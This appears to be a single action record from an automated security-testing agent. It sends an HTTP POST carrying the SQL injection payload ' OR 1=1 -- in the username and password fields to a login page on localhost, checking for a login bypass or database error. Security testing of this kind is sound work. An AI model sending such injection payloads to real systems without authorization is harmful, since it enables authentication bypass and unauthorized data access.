# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check for login bypass or DB error","directly_call_identifier":"sqli_payload_3_or_1_1","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=' OR 1=1 --\u0026password=' OR 1=1 --","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/login.php"},"next_movements":[{"id":"send_payload_3","op":"doing"}]}
```

